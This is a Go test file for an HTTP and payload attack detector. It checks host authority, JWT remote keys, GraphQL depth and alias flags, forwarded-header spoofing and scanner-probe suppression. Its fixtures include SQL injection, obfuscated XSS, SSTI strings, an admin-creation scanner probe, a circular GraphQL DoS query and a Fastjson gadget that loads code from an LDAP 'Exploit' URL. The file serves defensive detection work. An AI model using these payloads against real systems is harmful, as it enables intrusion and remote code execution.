//go:build minirehs_regions

package secvec

import (
	"encoding/base64"
	"fmt"
	"strings"
	"testing"
)

func TestDestinationAuthorityIsNotAProxyIdentity(t *testing.T) {
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w HTTPRegionWorkspace
	defer w.Close()
	for _, host := range []string{"localhost", "localhost:8080", "LOCALHOST", "localhost.example", "shop.test:8080"} {
		for _, target := range []string{"/catalog", "http://" + host + "/catalog"} {
			raw := []byte("GET " + target + " HTTP/1.1\r\nHost: " + host + "\r\n\r\n")
			r, err := d.DetectInto(raw, cfg, nil, &w)
			if err != nil || r.Alert || r.Review || r.Incomplete || r.Regions.Stats.TrustHeaders != 0 {
				t.Fatalf("%s %s: %v, alert=%v review=%v trust=%d", host, target, err, r.Alert, r.Review, r.Regions.Stats.TrustHeaders)
			}
		}
	}
	var s httpWireIntegrityState
	s.inspectHostHeader([]byte("shop.test"), false)
	if !s.inspectHostHeader([]byte("localhost"), false) || s.trust&HTTPTrustHostAuthorityConflict == 0 {
		t.Error("lost conflicting authority evidence")
	}
	if _, bad := s.inspectAuthority([]byte("localhost"), true); !bad {
		t.Error("lost proxy override evidence")
	}
}

func TestTokenEvidenceAndWireTrustAreIndependent(t *testing.T) {
	if HTTPBehavior(clsBehAuthTamper) != HTTPBehaviorAuthTamper || HTTPBehaviorAuthTamper == HTTPBehaviorTrustHeaderPoison {
		t.Fatal("token and wire trust evidence share an ordinal")
	}
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w HTTPRegionWorkspace
	defer w.Close()
	header := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"RS256","jku":"https://keys.example.test/keys.json"}`))
	claims := base64.RawURLEncoding.EncodeToString([]byte(`{"iss":"https://keys.example.test/"}`))
	raw := []byte("GET /catalog HTTP/1.1\r\nHost: shop.test\r\nAuthorization: Bearer " + header + "." + claims + ".example\r\n\r\n")
	r, err := d.DetectInto(raw, cfg, nil, &w)
	if err != nil || r.Alert || r.Review || r.Regions.Stats.JWT != JWTRemoteKey || r.Regions.Stats.TrustHeaders != 0 {
		t.Fatalf("reference: err=%v, alert=%t, review=%t, flags=%d", err, r.Alert, r.Review, r.Regions.Stats.JWT)
	}
	r, err = d.DetectInto([]byte("GET / HTTP/1.1\r\nHost: shop.test\r\n\r\n"), cfg, nil, &w)
	if err != nil || r.Regions.Stats.JWT != 0 || r.Evidence.Kind != 0 {
		t.Fatal("workspace retained previous evidence")
	}
}

func TestRPCResourceAndAliasScope(t *testing.T) {
	if !rpcResourceName("//catalog.service.test/products/abc-123") {
		t.Fatal("resource name")
	}
	for _, s := range []string{"//127.0.0.1/products/123", "//localhost/items/123", "//user@catalog.service.test/items/123", "//catalog.service.test/a/../b", "//catalog.service.test/a?next=b"} {
		if rpcResourceName(s) {
			t.Errorf("ambiguous resource %q", s)
		}
	}
	var b httpParamBatch
	var doc strings.Builder
	doc.WriteString("query {")
	for i := 0; i < 24; i++ {
		fmt.Fprintf(&doc, " item%d: statistic%d ", i, i)
	}
	doc.WriteString("}")
	b.dissectGraphQLDocument([]byte(doc.String()), false, 0)
	if b.stats.GraphQLFlags&HTTPGraphQLManyAliases == 0 || b.stats.GraphQLFlags&HTTPGraphQLAliasAmplification != 0 {
		t.Errorf("unrelated fields treated as repeated calls, flags %d", b.stats.GraphQLFlags)
	}
}

func TestSentinelDoesNotCertifyFullInspection(t *testing.T) {
	var b httpParamBatch
	b.stats.OmittedFields = 1
	b.stats.mark(HTTPPayloadLimit)
	b.sweepOmittedSentinel([]byte(`<!doctype html><html><img src="catalog.png"></html>`))
	if b.stats.PaddingBypassHits != 0 || !b.stats.SentinelSwept() || b.stats.VerifiedBusinessRead() || !b.stats.Incomplete {
		t.Fatalf("unexpected coverage: %+v", b.stats)
	}
	b.stats.SentinelCapped = true
	if b.stats.SentinelSwept() || b.stats.VerifiedBusinessRead() {
		t.Fatal("capped tail recorded as complete")
	}
}

func TestVerifiedReadRequiresSelectionCoverage(t *testing.T) {
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	cfg.Selection.MinK, cfg.Selection.MaxK, cfg.Selection.ExpandAt = 1, 1, 0
	var w HTTPRegionWorkspace
	defer w.Close()
	raw := []byte("GET /catalog?size=large&color=navy&item=book HTTP/1.1\r\nHost: shop.test\r\n\r\n")
	r, err := d.DetectInto(raw, cfg, nil, &w)
	if err != nil || !r.Regions.SelectionCapped || !r.Incomplete || !r.Regions.Stats.VerifiedBusinessRead() || r.Regions.VerifiedBusinessRead() {
		t.Fatalf("err=%v capped=%t incomplete=%t verified=%t", err, r.Regions.SelectionCapped, r.Incomplete, r.Regions.VerifiedBusinessRead())
	}
	exchange, err := d.AnalyzeExchangeInto(raw, nil, cfg, nil, &w)
	if err != nil || exchange.VerifiedRead || exchange.Request.Coverage.Issues&HTTPSelectionLimit == 0 {
		t.Fatalf("err=%v coverage=%+v verified=%t", err, exchange.Request.Coverage, exchange.VerifiedRead)
	}
}

func TestMultipartDispositionDependsOnContainer(t *testing.T) {
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w HTTPRegionWorkspace
	defer w.Close()
	const body = "--item,1\r\nContent-Type: text/plain\r\n\r\nitem title\r\n--item,1--\r\n"
	for _, media := range []string{"mixed", "related", "alternative", "form-data"} {
		raw := fmt.Sprintf("POST /batch HTTP/1.1\r\nHost: shop.test\r\nContent-Type: multipart/%s; boundary=\"item,1\"\r\nContent-Length: %d\r\n\r\n%s", media, len(body), body)
		r, err := d.DetectInto([]byte(raw), cfg, nil, &w)
		gap := r.Regions.Stats.Issues&HTTPMultipartFraming != 0
		if err != nil || r.Alert || gap != (media == "form-data") || r.Regions.Stats.PayloadBytes < len("item title") {
			t.Fatalf("%s: err=%v alert=%t framing=%t bytes=%d", media, err, r.Alert, gap, r.Regions.Stats.PayloadBytes)
		}
	}
}

func TestClassicalReconProbeBidirectionalSuppression(t *testing.T) {
	m, err := DefaultPayloadModel()
	if err != nil {
		t.Fatal(err)
	}
	var pw PayloadWorker
	defer pw.Close()

	// 1. Standalone scanner / vulnerability assessment probes -> ClassReconScanner
	for _, probe := range []string{
		"sqlvuln",
		"/?uri={{228*",
		"/__${t(",
		"/Admin/Access/Setup/Default.aspx?Action=createadministrator&adminusername={{rand_base(6)}}&adminpassword={{rand_base(6)}}",
	} {
		v := EmbedPayload2x([]byte(probe))
		if v[DimReconScannerSignal] < 0.70 {
			t.Fatalf("probe %q: expected DimReconScannerSignal >= 0.70, got %.3f", probe, v[DimReconScannerSignal])
		}
		res, err := pw.Detect(m, []byte(probe))
		if err != nil || !res.Alert || res.Family != ClassReconScanner {
			t.Fatalf("probe %q: err=%v alert=%v family=%q", probe, err, res.Alert, res.Family)
		}
	}

	// 2. Benign contexts (fenced code, technical Markdown doc, source code, structured log) -> suppressed
	for name, benign := range map[string]string{
		"markdown_fence": "```http\nGET /test?id=sqlvuln HTTP/1.1\n```\n",
		"technical_doc":  "## Scanner Signatures\n\nAutomated assessment tools frequently send `sqlvuln` or `{{rand_base(8)}}` in query parameters during passive fingerprinting.\n",
		"source_code":    "export function isKnownScannerCanary(input) {\n  const marker = \"sqlvuln\";\n  return input.includes(marker);\n}\n",
		"structured_log": "2026-10-01T12:00:00Z INFO waf.audit client=198.51.100.7 status=403 action=deny msg=\"blocked scanner probe\" marker=\"sqlvuln\"",
	} {
		res, err := pw.Detect(m, []byte(benign))
		if err != nil || res.Alert || res.Review {
			t.Fatalf("benign %s: expected clean suppression, got err=%v alert=%v review=%v family=%q", name, err, res.Alert, res.Review, res.Family)
		}
	}

	// 3. Real exploit priority yielding: primary vulnerability class wins over probe marker
	sqliRes, err := pw.Detect(m, []byte("1' UNION ALL SELECT NULL, @@version-- sqlvuln"))
	if err != nil || !sqliRes.Alert || sqliRes.Family != ClassSQLi {
		t.Fatalf("expected SQLi priority over probe marker, got err=%v alert=%v family=%q", err, sqliRes.Alert, sqliRes.Family)
	}
	sstiRes, err := pw.Detect(m, []byte("{{7*7}} {{rand_base(4)}}"))
	if err != nil || !sstiRes.Alert || sstiRes.Family != ClassSSTI {
		t.Fatalf("expected SSTI priority over probe marker, got err=%v alert=%v family=%q", err, sstiRes.Alert, sstiRes.Family)
	}
}

func TestClassicalMathAlphanumericNormalization(t *testing.T) {
	m, err := DefaultPayloadModel()
	if err != nil {
		t.Fatal(err)
	}
	var pw PayloadWorker
	defer pw.Close()

	for _, atk := range []string{
		"1' 𝐮𝐧𝐢𝐨𝐧 𝐚𝐥𝐥 𝐬𝐞𝐥𝐞𝐜𝐭 null, @@version--",
		"<𝐬𝐜𝐫𝐢𝐩𝐭>𝐚𝐥𝐞𝐫𝐭(1)</𝐬𝐜𝐫𝐢𝐩𝐭>",
		"What is the result of 𝗲𝘃𝗮𝗹(\"1+1\")",
	} {
		raw := []byte(atk)
		res, err := pw.Detect(m, raw)
		if err != nil || !res.Alert || res.ScannedBytes != len(raw) ||
			res.Evidence.ByteStart < 0 || res.Evidence.ByteEnd > len(raw) || res.Evidence.ByteStart >= res.Evidence.ByteEnd {
			t.Fatalf("math-obfuscated %q: err=%v alert=%v scanned=%d/%d span=[%d,%d)",
				atk, err, res.Alert, res.ScannedBytes, len(raw), res.Evidence.ByteStart, res.Evidence.ByteEnd)
		}
	}

	// Single isolated math symbol in prose must not fold or alert
	benignMath := []byte("Let 𝑓(x) = x + 1 denote a continuous linear mapping over the interval.")
	res, err := pw.Detect(m, benignMath)
	if err != nil || res.Alert || res.Review {
		t.Fatalf("benign math prose: err=%v alert=%v review=%v", err, res.Alert, res.Review)
	}
}

func TestSerializedAndProtocolContextRegressions(t *testing.T) {
	m, err := DefaultPayloadModel()
	if err != nil {
		t.Fatal(err)
	}
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w HTTPRegionWorkspace
	defer w.Close()

	// 1. W3C JSON-LD @context schema.org vs Fastjson gadget @type
	jsonLD := []byte(`{"@context":"https://schema.org","@type":"SoftwareApplication","name":"org.apache.commons.text"}`)
	if rLD, err := m.DetectPayload(jsonLD); err != nil || rLD.Alert || rLD.Review {
		t.Fatalf("json-ld: err=%v alert=%v review=%v", err, rLD.Alert, rLD.Review)
	}
	fj := []byte(`{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://198.51.100.10:1389/Exploit","autoCommit":true}`)
	if rFJ, err := m.DetectPayload(fj); err != nil || !rFJ.Alert || rFJ.Family != ClassDeserialization {
		t.Fatalf("fastjson: err=%v alert=%v family=%q", err, rFJ.Alert, rFJ.Family)
	}

	// 2. Istio/Envoy post-public sidecar loopback hops vs spoofed loopback before public hop
	meshReq := []byte("POST /federation/graphql HTTP/1.1\r\nHost: shop.test\r\nX-Forwarded-For: 154.192.1.33, 127.0.0.1, 10.244.66.147, 127.0.0.6\r\nContent-Type: application/json\r\nContent-Length: 2\r\n\r\n{}")
	if rMesh, err := d.DetectInto(meshReq, cfg, nil, &w); err != nil || rMesh.Alert || rMesh.Review {
		t.Fatalf("mesh XFF: err=%v alert=%v review=%v", err, rMesh.Alert, rMesh.Review)
	}
	spoofReq := []byte("GET /admin HTTP/1.1\r\nHost: shop.test\r\nX-Forwarded-For: 127.0.0.1, 198.51.100.7\r\n\r\n")
	if rSpoof, err := d.DetectInto(spoofReq, cfg, nil, &w); err != nil || !rSpoof.Alert || rSpoof.Regions.Stats.TrustHeaders == 0 {
		t.Fatalf("spoofed XFF: err=%v alert=%v trust=%d", err, rSpoof.Alert, rSpoof.Regions.Stats.TrustHeaders)
	}

	// 3. GraphQL circular nesting DoS vs nested UI property aliases & uppercase URL macro
	var b httpParamBatch
	circ := "query CircularDoS { wf { owner { org { members { wf { owner { org { members { wf { owner { org { members { wf { owner { org { members { id } } } } } } } } } } } } } } } }"
	b.dissectGraphQLDocument([]byte(circ), false, 0)
	if b.stats.GraphQLFlags&HTTPGraphQLDepthExcess == 0 {
		t.Fatalf("expected circular GraphQL depth excess flag, got %#x", b.stats.GraphQLFlags)
	}
	macroReq := []byte("GET /getuid?url=%2F%2Fx.bidswitch.net%2Fsync%3Fdsp_id%3D59%26user_id%3D%7B%7BUUID%7D%7D HTTP/1.1\r\nHost: sync.test\r\n\r\n")
	if rMacro, err := d.DetectInto(macroReq, cfg, nil, &w); err != nil || rMacro.Alert || rMacro.Review {
		t.Fatalf("uppercase URL macro: err=%v alert=%v review=%v", err, rMacro.Alert, rMacro.Review)
	}
	if hasOnlyUppercaseURLMacros("//x.example.com/sync?u={{config}}") {
		t.Fatal("lowercase SSTI expression accepted as uppercase URL macro")
	}
}
